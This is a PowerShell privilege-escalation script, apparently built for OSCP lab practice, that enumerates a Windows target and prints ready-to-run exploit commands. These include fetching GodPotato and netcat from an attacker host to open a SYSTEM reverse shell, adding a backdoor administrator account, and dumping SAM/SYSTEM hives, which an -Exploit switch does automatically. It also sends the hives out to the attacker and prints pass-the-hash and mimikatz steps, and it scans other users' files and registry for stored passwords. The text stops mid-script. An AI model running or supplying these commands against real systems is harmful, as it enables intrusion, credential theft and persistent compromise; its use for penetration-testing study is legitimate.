#Requires -Version 3.0
<#
  win-privesc.ps1  -  OSCP Windows Privilege Escalation  (TOOLSET sector 03)
  =========================================================================
  Runs ON a low-priv Windows target. ENUMERATE -> FLAG every PEN-200 ch.17 vector ->
  print the EXACT exploit command (quick-wins first). Optionally auto-does the SAFE
  high-value exploit (SAM/SYSTEM dump when SeBackup/Backup Operators present).

  Detection + advice by default (legal, non-destructive). Destructive steps (binary
  replace, reboot, MSI) are emitted as ready copy-paste commands you run deliberately.

  Usage (on target):
    powershell -ep bypass -f win-privesc.ps1
    powershell -ep bypass -f win-privesc.ps1 -KaliIP 192.168.56.102        # fills next-step cmds
    powershell -ep bypass -f win-privesc.ps1 -KaliIP 192.168.56.102 -Exploit   # + auto SAM dump if SeBackup
    powershell -ep bypass -f win-privesc.ps1 -LogFile C:\Windows\Temp\wpe.txt  # ALSO write everything to
                                                                                # a file -- for shells that
                                                                                # don't reliably show output
                                                                                # (webshells, some exec-over-
                                                                                # SMB tools with no console)
  Or paste into a session then:  . .\win-privesc.ps1
#>
param(
    [string]$KaliIP = "192.168.49.96",   # current Kali IP -- update here if it changes (e.g. new exam VPN)
    [switch]$Exploit,
    [switch]$Quick,
    [string]$LogFile = ""
)
$ErrorActionPreference = "SilentlyContinue"
$ProgressPreference    = "SilentlyContinue"
$script:Findings = @()

# ---- -LogFile support -----------------------------------------------------------------------
# Write-Host writes straight to the console HOST, not the success output stream -- plain `>`/
# Out-File redirection does NOT capture it, and in a limited/non-interactive shell (webshell,
# some exec-over-SMB tools with no attached console) it can be silently lost with nowhere to go.
# Fix: shadow Write-Host itself so every existing call site in this script (22 of them) gets
# captured automatically, without needing to touch each one individually.
if($LogFile){
    try{
        "==== win-privesc.ps1 log -- target=$env:COMPUTERNAME user=$env:USERNAME start=$(Get-Date -Format 'yyyy-MM-dd HH:mm:ss') ====" | Set-Content -Path $LogFile -Encoding UTF8 -ErrorAction Stop
    }catch{
        # note: a nonexistent DRIVE letter (e.g. Z:\...) makes PowerShell throw a misleading
        # "parameter 'Encoding' not found" here instead of a clear path error -- don't just print
        # the raw exception, always give an actionable hint too.
        Microsoft.PowerShell.Utility\Write-Host "[-] Could not create -LogFile '$LogFile' ($($_.Exception.Message)) -- check the drive/folder exists and is writable. Continuing WITHOUT file logging." -ForegroundColor Red
        $LogFile = ""
    }
}
if($LogFile){
    function Write-Host {
        param(
            [Parameter(Position=0, ValueFromPipeline=$true)][object]$Object,
            [System.ConsoleColor]$ForegroundColor,
            [System.ConsoleColor]$BackgroundColor,
            [switch]$NoNewline
        )
        process{
            $null = $PSBoundParameters.Remove('Object')
            Microsoft.PowerShell.Utility\Write-Host $Object @PSBoundParameters
            try{ Add-Content -Path $LogFile -Value ([string]$Object) -Encoding UTF8 -ErrorAction Stop }catch{}
        }
    }
    Write-Host "[i] Logging everything to $LogFile (in case this shell doesn't show output reliably)" -ForegroundColor Cyan
}

function Sec($t){ Write-Host "`n=== $t ===" -ForegroundColor Cyan }
function Info($m){ Write-Host "    $m" -ForegroundColor Gray }
function Good($m){ Write-Host "[+] $m" -ForegroundColor Green }
function Vuln($sev,$title,$evidence,$exploit){
    $col = if($sev -in 'CRIT','HIGH'){'Red'}elseif($sev -eq 'MED'){'Yellow'}else{'DarkCyan'}
    Write-Host "[!] <$sev> $title" -ForegroundColor $col
    if($evidence){ Write-Host "      evidence: $evidence" -ForegroundColor DarkGray }
    if($exploit){ Write-Host "      exploit : $exploit" -ForegroundColor Yellow }
    $script:Findings += [pscustomobject]@{Sev=$sev;Title=$title;Exploit=$exploit}
}
# returns the granted right string if current user / Users / Everyone / Auth Users can write to $Path
function Get-Writable($Path){
    if(-not $Path -or -not (Test-Path $Path)){ return $null }
    $me = "$env:USERDOMAIN\$env:USERNAME"
    $acl = Get-Acl $Path 2>$null; if(-not $acl){ return $null }
    foreach($r in $acl.Access){
        $id = $r.IdentityReference.Value
        if($id -match 'Everyone|\\Users$|Authenticated Users|\\Users |BUILTIN\\Users' -or $id -eq $me){
            if($r.FileSystemRights -match 'Write|Modify|FullControl'){ return "$id : $($r.FileSystemRights)" }
        }
    }
    return $null
}
function Clean-Path($p){ if($p -match '^\s*"([^"]+)"'){$matches[1]}elseif($p -match '^\s*([^\s]+\.exe)'){$matches[1]}else{($p -split '\s')[0]} }

Write-Host "==== win-privesc.ps1  -  target=$env:COMPUTERNAME  user=$env:USERNAME  Kali=$KaliIP ====" -ForegroundColor Magenta

# ---------------------------------------------------------------- 1. situational awareness
Sec "1. Situational awareness"
$os = Get-CimInstance Win32_OperatingSystem
Good "OS: $($os.Caption) $($os.Version) ($($os.OSArchitecture))  build $($os.BuildNumber)"
Good "User: $(whoami)   Host: $env:COMPUTERNAME"
Info ("Groups: " + ((whoami /groups /fo csv 2>$null | ConvertFrom-Csv | Select-Object -Expand 'Group Name') -join ', '))
$hotfix = (Get-CimInstance Win32_QuickFixEngineering | Measure-Object).Count
Info "Installed hotfixes: $hotfix   (few hotfixes => kernel-exploit candidate)"
Info ("Local admins: " + ((Get-LocalGroupMember Administrators 2>$null | Select-Object -Expand Name) -join ', '))
Info ("Local users: "  + ((Get-LocalUser 2>$null | ForEach-Object { "$($_.Name)$(if(-not $_.Enabled){'(disabled)'})" }) -join ', '))
Info ("Local groups: " + ((Get-LocalGroup 2>$null | Select-Object -Expand Name) -join ', '))
# which found cred gets you WHICH remote access (RDP vs WinRM)
foreach($g in 'Remote Desktop Users','Remote Management Users'){
    $mem = (Get-LocalGroupMember $g 2>$null | Select-Object -Expand Name) -join ', '
    if($mem){ Info "$g members: $mem  -> reachable via $(if($g -match 'Desktop'){'RDP (xfreerdp /u:.. /p:..)'}else{'WinRM (evil-winrm -u .. -p ..)'}) with their creds" }
}
# network (pivot / AD discovery)
Get-NetIPAddress -AddressFamily IPv4 2>$null | Where-Object { $_.IPAddress -notmatch '^127\.' } | ForEach-Object { Info "ip: $($_.IPAddress)/$($_.PrefixLength) on $($_.InterfaceAlias)" }
$gw = (Get-NetRoute -DestinationPrefix '0.0.0.0/0' 2>$null | Select-Object -First 1).NextHop; if($gw){ Info "gateway: $gw" }
$hh = Get-History 2>$null; if($hh){ Info "In-session Get-History: $($hh.Count) entries -> review for typed creds (h = Get-History; $hh[0].CommandLine)" }

# ---------------------------------------------------------------- 1b. installed apps (3rd-party = privesc/DLL-hijack surface)
Sec "1b. Installed applications (non-Microsoft = attack surface -> searchsploit the version)"
$nonMsInstallDirs = @()
foreach($rk in "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall\*",
               "HKLM:\SOFTWARE\Wow6432Node\Microsoft\Windows\CurrentVersion\Uninstall\*"){
    Get-ItemProperty $rk 2>$null | Where-Object { $_.DisplayName -and $_.Publisher -notmatch 'Microsoft' } |
        Select-Object -Unique DisplayName,DisplayVersion,InstallLocation |
        ForEach-Object {
            Info "app: $($_.DisplayName) $($_.DisplayVersion)  @ $($_.InstallLocation)"
            if($_.InstallLocation){ $nonMsInstallDirs += $_.InstallLocation }
        }
}
# ---------------------------------------------------------------- 1c. non-OS / unsigned running processes (hijack candidates)
Sec "1c. Non-OS running processes (privesc / DLL-hijack candidates)"
$nonMsProcPaths = @()
Get-Process 2>$null | Where-Object { $_.Path -and $_.Path -notlike "C:\Windows\*" } | Select-Object -Unique Name,Id,Path | ForEach-Object {
    $sig = (Get-AuthenticodeSignature $_.Path 2>$null)
    $tag = if(-not $sig.SignerCertificate){'UNSIGNED'}elseif($sig.SignerCertificate.Subject -notmatch 'Microsoft'){'signed-nonMS'}else{'MS'}
    if($tag -ne 'MS'){
        Info "proc: $($_.Name) (pid $($_.Id)) [$tag] $($_.Path)  (running as higher priv? -> hijack its binary/DLL)"
        $nonMsProcPaths += $_.Path
    }
}
# ---------------------------------------------------------------- 1d. embedded credentials in custom/non-MS binaries
# The broadened cred-content grep (section 4) deliberately EXCLUDES .exe/.dll to avoid noise from OS
# binaries -- but a hardcoded credential inside a custom/3rd-party tool (admin utility, internal deploy
# script compiled to .exe, etc.) is a real, recurring OSCP finding and would otherwise be invisible.
# Scope tightly: only the non-Microsoft install dirs + non-OS running processes already identified above,
# not every .exe on disk. Select-String works fine against binary content for ASCII substrings (verified).
Sec "1d. Custom binaries - embedded credential scan"
$customBinaries = @($nonMsProcPaths)
foreach($d in $nonMsInstallDirs){
    if(Test-Path $d){ $customBinaries += (Get-ChildItem $d -Include *.exe,*.dll -Recurse -ErrorAction SilentlyContinue 2>$null | Select-Object -Expand FullName) }
}
$script:exeCredHits = 0
foreach($exe in ($customBinaries | Select-Object -Unique)){
    if($script:exeCredHits -ge 5){ break }
    if(-not (Test-Path $exe)){ continue }
    if((Get-Item $exe -EA 0).Length -gt 50MB){ continue }
    # note: deliberately NOT matching a bare "-p <value>" pattern -- CLI tools' own embedded --help/usage
    # text ("-p <password>") would false-positive constantly; only match actual assignment-shaped hits.
    $m = Select-String -Path $exe -Pattern 'password\s*[:=]|passwd\s*[:=]|api[_-]?key\s*[:=]' -Encoding Default -ErrorAction SilentlyContinue 2>$null | Select-Object -First 1
    if($m){
        $script:exeCredHits++
        $snippet = $m.Line.Trim(); if($snippet.Length -gt 120){ $snippet = $snippet.Substring(0,120) }
        Vuln "MED" "Possible hardcoded credential in custom binary: $(Split-Path $exe -Leaf)" "$exe -- $snippet" "strings `"$exe`" | Select-String -Pattern pass,pwd,key  (or exfil to Kali: strings <exe> | grep -i pass) -> may be a service/DB/API credential -> try it everywhere"
    }
}

# ---------------------------------------------------------------- 2. token privileges
Sec "2. Token privileges (whoami /priv)"
$priv = whoami /priv 2>$null | Out-String
if($priv -match 'SeImpersonatePrivilege|SeAssignPrimaryTokenPrivilege'){
    Vuln "CRIT" "SeImpersonate/SeAssignPrimaryToken -> Potato = instant SYSTEM" "priv enabled" `
      "iwr http://$KaliIP/GodPotato.exe -Outfile gp.exe; iwr http://$KaliIP/nc.exe -Outfile nc.exe; .\gp.exe -cmd `"cmd /c nc.exe $KaliIP 443 -e cmd.exe`"    # BEST: on Kali run 'nc -lvnp 443' -> catch a SYSTEM shell, NO login needed"
    Info "ALT create an admin user: .\gp.exe -cmd `"cmd /c net user hax P@ssw0rd123! /add & net localgroup administrators hax /add`""
    Info ">> then ACCESS user 'hax' (pass P@ssw0rd123!):"
    Info "     from Kali (WinRM 5985): evil-winrm -i $env:COMPUTERNAME -u hax -p 'P@ssw0rd123!'"
    Info "     from Kali (SMB 445)   : impacket-psexec 'hax:P@ssw0rd123!@<target-ip>'   (SYSTEM shell)"
    Info "     from Kali (RDP 3389)  : xfreerdp /u:hax /p:'P@ssw0rd123!' /v:<target-ip> +clipboard"
    Info "     LOCAL (this shell, no open port): iwr http://$KaliIP/RunasCs.exe -Outfile r.exe; .\r.exe hax 'P@ssw0rd123!' `"cmd.exe`" -r $KaliIP`:443   # catch on Kali"
}
if($priv -match 'SeBackupPrivilege'){
    Vuln "CRIT" "SeBackupPrivilege -> dump SAM/SYSTEM = Admin via Pass-the-Hash" "priv enabled" `
      "reg save hklm\sam C:\Temp\sam & reg save hklm\system C:\Temp\system"
    Info "  exfil to Kali: copy C:\Temp\sam \\$KaliIP\share\  (impacket-smbserver share . -smb2support)  OR iwr over http upload"
    Info "  on Kali: impacket-secretsdump -sam sam -system system LOCAL   -> copy the Administrator NT hash"
    Info "  PASS-THE-HASH (no password needed): evil-winrm -i <target-ip> -u Administrator -H <NThash>"
    Info "                                or:   impacket-psexec -hashes :<NThash> Administrator@<target-ip>   # SYSTEM shell -> proof.txt"
    if($Exploit){
        New-Item C:\Temp -ItemType Directory -Force | Out-Null
        reg save hklm\sam C:\Temp\sam /y | Out-Null; reg save hklm\system C:\Temp\system /y | Out-Null
        if(Test-Path C:\Temp\sam){ Good "AUTO-EXPLOIT: saved C:\Temp\sam + C:\Temp\system -> exfil then secretsdump (LOCAL) -> PtH the Administrator hash (above)" }
    }
}
if($priv -match 'SeRestorePrivilege'){ Vuln "HIGH" "SeRestorePrivilege -> overwrite protected files / utilman trick" "" "write to protected paths; e.g. replace C:\Windows\System32\Utilman.exe" }
if($priv -match 'SeTakeOwnershipPrivilege'){ Vuln "HIGH" "SeTakeOwnershipPrivilege" "" "takeown /f C:\Windows\System32\Utilman.exe ; icacls ... /grant ...:F ; then swap" }
if($priv -match 'SeLoadDriverPrivilege'){ Vuln "HIGH" "SeLoadDriverPrivilege -> load vuln driver (Capcom/EoP)" "" "load a signed-vulnerable driver -> SYSTEM (see EoPLoadDriver)" }
if($priv -match 'SeManageVolumePrivilege'){ Vuln "HIGH" "SeManageVolumePrivilege -> arbitrary write" "" "SeManageVolumeExploit.exe -> full control of C:\ -> DLL hijack a service" }
if($priv -match 'SeDebugPrivilege'){
    Vuln "MED" "SeDebugPrivilege" "" "mimikatz sekurlsa::logonpasswords (dump lsass) -> hashes/plaintext of logged-on users -> PtH: evil-winrm -i <ip> -u <user> -H <hash>"
    # precondition check only (NOT live LSASS access) -- tells you whether the advice above will actually work
    $ppl = (Get-ItemProperty "HKLM:\SYSTEM\CurrentControlSet\Control\Lsa" -Name RunAsPPL -EA 0).RunAsPPL
    $wdigest = (Get-ItemProperty "HKLM:\SYSTEM\CurrentControlSet\Control\SecurityProviders\WDigest" -Name UseLogonCredential -EA 0).UseLogonCredential
    if($ppl -ge 1){
        Info "LSA Protection (RunAsPPL) is ENABLED -> plain 'sekurlsa::logonpasswords' will FAIL against a PPL-protected lsass; use mimikatz's signed-driver bypass (!+ / mimidrv.sys, needs SeLoadDriver/Admin), or dump via comsvcs.dll MiniDump + pypykatz OFFLINE instead of assuming the plain command works"
    } else {
        Info "LSA Protection (RunAsPPL) NOT enabled -> plain 'sekurlsa::logonpasswords' should work directly against lsass"
    }
    if($wdigest -eq 1){ Info "WDigest UseLogonCredential=1 -> lsass caches REVERSIBLE plaintext passwords -> 'sekurlsa::wdigest' likely recovers CLEARTEXT, not just NTLM hashes" }
}

# ---------------------------------------------------------------- 3. notable groups
Sec "3. Notable group memberships"
$grp = whoami /groups 2>$null | Out-String
foreach($g in 'Backup Operators','Server Operators','DnsAdmins','Hyper-V Administrators','Print Operators'){
    if($grp -match [regex]::Escape($g)){
        $ex = switch($g){
            'Backup Operators'{'reg save hklm\sam s & reg save hklm\system y -> secretsdump LOCAL -> PtH: evil-winrm -i <ip> -u Administrator -H <NThash> (same as SeBackup above)'}
            'Server Operators'{'sc.exe config <svc> binPath= "cmd /c net user hax P@ssw0rd123! /add & net localgroup administrators hax /add" ; sc.exe stop <svc> & sc.exe start <svc>   # then ACCESS hax - see END note'}
            'DnsAdmins'{'dnscmd /config /serverlevelplugindll \\'+$KaliIP+'\dll\mal.dll ; restart DNS -> SYSTEM'}
            default{'group-specific escalation - check HackTricks'}
        }
        Vuln "HIGH" "Member of '$g'" "" $ex
    }
}

# ---------------------------------------------------------------- 4. sensitive information
Sec "4. Sensitive information (quick wins)"
# PowerShell history -- PSReadLine history is a PER-USER file, not a machine-wide log. Checking only
# the CURRENT user's own history (via Get-PSReadlineOption) misses every OTHER user's typed commands --
# the exact same class of bug already fixed for PuTTY/WinSCP sessions earlier (creds typed by a more
# privileged user who RDP'd/logged on before you). Check every user's history file directly instead.
$histPattern = 'password|passwd|pwd|cred|secret|token|api[_-]?key|-p |-pass|ConvertTo-SecureString|/user:'
$histHits = 0
foreach($histFile in @((Get-PSReadlineOption).HistorySavePath) + (Get-ChildItem "C:\Users\*\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt" -ErrorAction SilentlyContinue 2>$null | Select-Object -Expand FullName) | Select-Object -Unique){
    if(-not $histFile -or -not (Test-Path $histFile)){ continue }
    $owner = if($histFile -match '\\Users\\([^\\]+)\\'){ $matches[1] } else { $env:USERNAME }
    $hit = Select-String -Path $histFile -Pattern $histPattern -ErrorAction SilentlyContinue 2>$null
    if($hit){
        $histHits++
        Vuln "HIGH" "PowerShell history contains secrets (user: $owner)" "$histFile" "type `"$histFile`" -> USE the cred: runas /user:<user> cmd (local) | evil-winrm -i <ip> -u <user> -p '<pass>' | impacket-psexec '<user>:<pass>@<ip>'"
    } else {
        Info "PS history present, no obvious secrets (user: $owner): $histFile"
    }
}
if($histHits -eq 0 -and -not (Get-PSReadlineOption).HistorySavePath){ Info "PSReadLine history unavailable in this session (non-interactive exec context?) -- if you land an interactive shell later, re-check" }
# config files w/ creds
foreach($f in "C:\xampp\passwords.txt","C:\xampp\mysql\bin\my.ini","C:\inetpub\wwwroot\web.config",
              "C:\Windows\Panther\Unattend.xml","C:\Windows\Panther\Unattended.xml","C:\Windows\Panther\Unattend\Unattend.xml",
              "C:\Windows\system32\sysprep\sysprep.xml","C:\unattend.xml","C:\autounattend.xml",
              "$env:APPDATA\Microsoft\Remote Desktop Connection Manager\RDCMan.settings",
              "C:\ProgramData\McAfee\Common Framework\SiteList.xml",
              "$env:USERPROFILE\.aws\credentials","$env:USERPROFILE\.ssh\id_rsa"){
    if(Test-Path $f){ Vuln "HIGH" "Sensitive file present" "$f" "type `"$f`"  -> creds: evil-winrm/psexec/runas as that user | unattend pw is base64: on Kali 'echo <b64>|base64 -d' | id_rsa: chmod 600; ssh -i key <user>@<ip> | RDCMan.settings: DPAPI-encrypted -> mimikatz dpapi::cred (run as that user) | SiteList.xml: XOR-obfuscated w/ known key -> mcafee_sitelist decrypt" }
}
# FileZilla saved sessions (base64/AES password, not registry -- separate check)
foreach($fz in "$env:APPDATA\FileZilla\sitemanager.xml","$env:APPDATA\FileZilla\recentservers.xml"){
    if(Test-Path $fz){ Vuln "HIGH" "FileZilla saved sessions" "$fz" "type `"$fz`"  -> Pass field is base64 (or AES if a master password is set, usually isn't) -> decode -> ftp/sftp creds" }
}
# Sticky Notes DB -- people write passwords in sticky notes (cheap, real-world common)
Get-ChildItem "$env:LOCALAPPDATA\Packages\Microsoft.MicrosoftStickyNotes_*\LocalState\plum.sqlite" -ErrorAction SilentlyContinue 2>$null | ForEach-Object {
    Vuln "LOW" "Sticky Notes database present" "$($_.FullName)" "exfil + open with any sqlite3 viewer/browser -> people write passwords in sticky notes"
}
# locally-cached Group Policy Preferences cpassword (MS14-025) -- classic, AES key is PUBLISHED by Microsoft.
# Works even without SYSVOL/DC access: a domain-joined box caches GPP XML it has ever received.
foreach($gppRoot in "C:\ProgramData\Microsoft\Group Policy\History","$env:SystemRoot\SysVol"){
    Get-ChildItem $gppRoot -Recurse -Include *.xml -ErrorAction SilentlyContinue 2>$null | ForEach-Object {
        $m = Select-String -Path $_.FullName -Pattern 'cpassword="([^"]+)"' -ErrorAction SilentlyContinue
        if($m -and $m.Matches.Groups[1].Value){
            Vuln "CRIT" "GPP cpassword found (locally cached policy)" "$($_.FullName)" "cpassword is AES-256 encrypted with Microsoft's PUBLISHED key -> gpp-decrypt <cpassword>  (or CrackMapExec/nxc -M gpp_password) -> cleartext password"
        }
    }
}
# --- readable SAM/SYSTEM/SECURITY hive BACKUPS + shadow copies (dump -> secretsdump -> Pass-the-Hash) ---
function Test-Readable($p){ try{ $fs=[System.IO.File]::OpenRead($p); $fs.Close(); return $true }catch{ return $false } }
$hiveSets = @(
    @{N='Windows.old\config';   Dir='C:\Windows.old\Windows\System32\config'},
    @{N='Windows.old\System32'; Dir='C:\Windows.old\Windows\System32'},
    @{N='Windows.old (root)';   Dir='C:\Windows.old'},
    @{N='Repair';               Dir='C:\Windows\Repair'},
    @{N='RegBack';              Dir='C:\Windows\System32\config\RegBack'}
)
$hiveHits = @{}
foreach($h in $hiveSets){
    $sam="$($h.Dir)\SAM"; $sys="$($h.Dir)\SYSTEM"; $sec="$($h.Dir)\SECURITY"
    if(Test-Path $sam){
        if(Test-Readable $sam){
            $hiveHits[$sam]=$true
            $sysOk = (Test-Path $sys) -and (Test-Readable $sys)
            $ev = "$sam  (SYSTEM " + $(if($sysOk){"also readable"}else{"NOT readable - need it to decrypt"}) + ")"
            Vuln "CRIT" "Readable SAM hive backup ($($h.N)) -> dump local hashes = Admin via PtH" $ev `
              ("copy `"$sam`" `"$sys`"" + $(if(Test-Path $sec){" `"$sec`""}else{""}) + " %TEMP%\ ; exfil to Kali (copy to \\$KaliIP\share or iwr) ; impacket-secretsdump -sam SAM -system SYSTEM" + $(if(Test-Path $sec){" -security SECURITY"}else{""}) + " LOCAL  -> take Administrator NT hash -> evil-winrm -i <target-ip> -u Administrator -H <NThash>  (no password)")
        } else {
            Info "SAM backup exists but not readable by you: $sam  (try SeBackup/shadow copy, or icacls `"$sam`")"
        }
    }
}
# catch-all: SAM/SYSTEM/SECURITY ANYWHERE under Windows.old (non-standard placement) that you can read
if(Test-Path 'C:\Windows.old'){
    Get-ChildItem 'C:\Windows.old' -Recurse -Include SAM,SYSTEM,SECURITY -File -Force -ErrorAction SilentlyContinue |
      Where-Object { -not $hiveHits[$_.FullName] -and (Test-Readable $_.FullName) } |
      Select-Object -First 12 | ForEach-Object {
        Vuln "CRIT" "Readable registry hive under Windows.old" "$($_.FullName)" `
          "copy this + the matching SYSTEM to Kali -> impacket-secretsdump -sam SAM -system SYSTEM LOCAL -> Administrator NT hash -> evil-winrm -u Administrator -H <hash>"
      }
}
# SeriousSAM / HiveNightmare (CVE-2021-36934): live config hives readable by BUILTIN\Users via shadow copy
$samAcl = (cmd /c "icacls C:\Windows\System32\config\SAM" 2>$null) -join ' '
if($samAcl -match 'BUILTIN\\Users:\(I\)\(RX\)' -or $samAcl -match 'BUILTIN\\Users:\(RX\)'){
    Vuln "CRIT" "SeriousSAM / HiveNightmare (CVE-2021-36934): SAM readable by Users" "icacls shows BUILTIN\Users:(RX) on C:\Windows\System32\config\SAM" `
      "a Volume Shadow Copy exposes the hives: copy from \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\Windows\System32\config\{SAM,SYSTEM,SECURITY} (use the SharpPrivEsc.exe HiveNightmare helper or a VSS) -> impacket-secretsdump ... LOCAL -> PtH Administrator hash"
}
# cmdkey
$ck = cmdkey /list 2>$null | Out-String
if($ck -match 'Target:'){ Vuln "MED" "Saved credentials (cmdkey)" (($ck -split "`n" | Select-String 'Target:') -join '; ') "runas /savecred /user:<user> cmd.exe" }
# registry autologon
$al = Get-ItemProperty "HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" 2>$null
if($al.DefaultPassword){ Vuln "HIGH" "Autologon password in registry" "user=$($al.DefaultUserName)" "reg query `"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon`" /v DefaultPassword  -> then evil-winrm -i <ip> -u $($al.DefaultUserName) -p '<pass>' | runas /user:$($al.DefaultUserName) cmd" }
# saved SSH/SFTP client sessions (PuTTY, WinSCP, VNC, OpenVPN) - a classic OSCP creds-in-registry vector.
# Checked per-hive (below) so it also covers OTHER logged-on users, not just the current one -- the
# interesting saved session is often a DIFFERENT (more privileged) account than the shell you're in.
function Check-CredHivesFor($hiveRoot, $label){
    # PuTTY: the SESSION NAME itself is a common place admins stash "user/pass" as a memory aid -- do NOT
    # gate on HostName being set (a session with no configured host was previously silently skipped).
    foreach($sk in Get-ChildItem "$hiveRoot\Software\SimonTatham\PuTTY\Sessions" -ErrorAction SilentlyContinue 2>$null){
        $sp = Get-ItemProperty $sk.PSPath 2>$null
        $sname = [System.Uri]::UnescapeDataString($sk.PSChildName)   # PuTTY %-encodes space/@/etc in the key name
        Vuln "HIGH" "PuTTY saved session$label`: $sname" "Host=$($sp.HostName) User=$($sp.UserName) ProxyUser=$($sp.ProxyUsername)" "reg query `"$($sk.Name)`" /v ProxyPassword  # ProxyPassword can be CLEARTEXT; also re-read the session NAME above -- it's sometimes the actual credential -> ssh $($sp.UserName)@$($sp.HostName)"
    }
    foreach($sk in Get-ChildItem "$hiveRoot\Software\Martin Prikryl\WinSCP 2\Sessions" -ErrorAction SilentlyContinue 2>$null){
        $sp = Get-ItemProperty $sk.PSPath 2>$null
        $sname = [System.Uri]::UnescapeDataString($sk.PSChildName)
        Vuln "HIGH" "WinSCP saved session$label`: $sname" "Host=$($sp.HostName) User=$($sp.Username) Pw=$($sp.Password)" "WinSCP password is ENCRYPTED (reversible unless a master pw): decrypt on Kali with 'winscppasswd $($sp.HostName) $($sp.Username) <encpw>' -- also check the session NAME above -> ssh/sftp in"
    }
    Get-ChildItem "$hiveRoot\Software\OpenVPN-GUI\configs" -ErrorAction SilentlyContinue 2>$null | ForEach-Object {
        $o = Get-ItemProperty $_.PSPath 2>$null
        if($o.'auth-data'){ Vuln "MED" "OpenVPN saved auth-data$label" "$($_.PSChildName)" "DPAPI-encrypted -> mimikatz dpapi::cred, or use as that logged-on user" }
    }
}
Check-CredHivesFor 'HKCU:' ''
foreach($vk in 'HKCU:\Software\ORL\WinVNC3\Password','HKLM:\SOFTWARE\RealVNC\vncserver','HKLM:\SOFTWARE\TightVNC\Server'){
    $vp = Get-ItemProperty $vk 2>$null
    if($vp.Password -or $vp.Passwd){ Vuln "MED" "VNC password in registry" "$vk" "VNC pw is DES-obfuscated with a fixed key -> decrypt with 'vncpwd' / metasploit vnc_decrypt" }
}
# SNMP community strings (promised in the coverage matrix, was never actually implemented -- added)
$snmp = Get-ItemProperty "HKLM:\SYSTEM\CurrentControlSet\Services\SNMP\Parameters\ValidCommunities" 2>$null
if($snmp){
    $comms = ($snmp.PSObject.Properties | Where-Object { $_.Name -notmatch '^PS' } | ForEach-Object { $_.Name }) -join ', '
    if($comms){ Vuln "MED" "SNMP community strings in registry" "$comms" "reg query `"HKLM\SYSTEM\CurrentControlSet\Services\SNMP\Parameters\ValidCommunities`"  -> try as passwords elsewhere (reuse), or for SNMP write-access on other hosts" }
}
# other LOGGED-ON users' hives (HKU\<SID> is only present while that user has an active/loaded session) --
# HKCU only ever reflects the CURRENT context; a saved PuTTY/WinSCP session belonging to a different,
# more-interesting user (e.g. an admin) is otherwise invisible.
$myHiveSid = ([System.Security.Principal.WindowsIdentity]::GetCurrent()).User.Value
Get-ChildItem "Registry::HKEY_USERS" -ErrorAction SilentlyContinue 2>$null |
  Where-Object { $_.PSChildName -match '^S-1-5-21-[\d-]+$' -and $_.PSChildName -ne $myHiveSid } |
  ForEach-Object {
    $sid = $_.PSChildName
    try { $owner = (New-Object System.Security.Principal.SecurityIdentifier($sid)).Translate([System.Security.Principal.NTAccount]).Value } catch { $owner = $sid }
    Check-CredHivesFor "Registry::HKEY_USERS\$sid" " (OTHER logged-on user: $owner)"
  }
# other users NOT currently logged on -- their hive isn't loaded, so the above misses them entirely.
# Don't `reg load` their NTUSER.DAT on the live target (risk of corrupting a file you don't own) --
# just check readability and advise exfil + OFFLINE parsing instead.
Get-ChildItem "C:\Users" -Directory -ErrorAction SilentlyContinue 2>$null |
  Where-Object { $_.Name -notin @($env:USERNAME,'Public','Default','Default User','All Users') } |
  ForEach-Object {
    $nt = Join-Path $_.FullName 'NTUSER.DAT'
    if((Test-Path $nt) -and (Test-Readable $nt)){
        Vuln "HIGH" "Another user's NTUSER.DAT is READABLE: $($_.Name)" "$nt" "exfil to Kali, DON'T reg-load it here -- offline-parse with 'hivexregedit --export' / 'reged' (or reg load on a disposable VM) -> check Software\SimonTatham\PuTTY, Martin Prikryl\WinSCP 2\Sessions, Winlogon autologon for that user's saved creds"
    }
  }
# browser saved passwords (present in SharpPrivEsc.cs but missing here -- added for parity).
# DPAPI-encrypted to the CURRENT user context; detect+advise only (no inline decrypt).
foreach($bp in "$env:LOCALAPPDATA\Google\Chrome\User Data\Default\Login Data","$env:LOCALAPPDATA\Microsoft\Edge\User Data\Default\Login Data"){
    if(Test-Path $bp){ Vuln "MED" "Browser saved passwords (Chromium)" "$bp" "exfil this + the sibling 'Local State' file -> decrypt with SharpChrome/mimikatz dpapi::chrome (as this user), or run LaZagne browsers on-target" }
}
Get-ChildItem "$env:APPDATA\Mozilla\Firefox\Profiles\*\logins.json" -ErrorAction SilentlyContinue 2>$null | ForEach-Object {
    Vuln "MED" "Browser saved passwords (Firefox)" "$($_.FullName)" "exfil this + the sibling key4.db -> decrypt with firefox_decrypt.py / LaZagne"
}
# broad credential-content grep across common web/app/user dirs (mirrors lin-privesc.sh's equivalent
# sweep -- INFO-level only / capped at 8 hits, so it stays a quick pointer and not noise)
if(-not $Quick){
    $credDirs = @("C:\inetpub","C:\xampp","C:\wamp","C:\wamp64","C:\ProgramData")
    foreach($u in (Get-ChildItem "C:\Users" -Directory -ErrorAction SilentlyContinue 2>$null)){
        foreach($sub in 'Desktop','Documents','Downloads'){ $credDirs += (Join-Path $u.FullName $sub) }
    }
    $script:credHits = 0
    foreach($d in $credDirs){
        if($script:credHits -ge 8){ break }
        if(-not (Test-Path $d)){ continue }
        Get-ChildItem $d -Recurse -File -ErrorAction SilentlyContinue 2>$null |
          Where-Object { $_.Extension -notmatch '^\.(exe|dll|png|jpg|jpeg|gif|ico|bmp|log|zip|msi|pdb|sys)$' -and $_.Length -gt 0 -and $_.Length -lt 2MB } |
          Select-Object -First 500 |
          ForEach-Object {
            if($script:credHits -ge 8){ return }
            if(Select-String -Path $_.FullName -Pattern 'password|passwd|secret|api[_-]?key' -List -ErrorAction SilentlyContinue 2>$null){
                $script:credHits++
                Info "possible creds in: $($_.FullName)"
            }
          }
    }
}
# file search (quick, user dirs) - broadened to office docs / configs (common OSCP cred stores)
if(-not $Quick){
    Get-ChildItem "$env:USERPROFILE\Desktop","$env:USERPROFILE\Documents","C:\Users\Public" -Include *.kdbx,*password*,*cred*.txt,*.ini,*.config,*.xml,*.docx,*.xlsx,*.pdf,*login*,*auth* -Recurse 2>$null |
        Select-Object -First 20 | ForEach-Object { Vuln "MED" "Interesting file" "$($_.FullName)" "type `"$($_.FullName)`"  (or exfil office/pdf to Kali)" }
}
# Wi-Fi cleartext passwords (netsh) - classic freebie
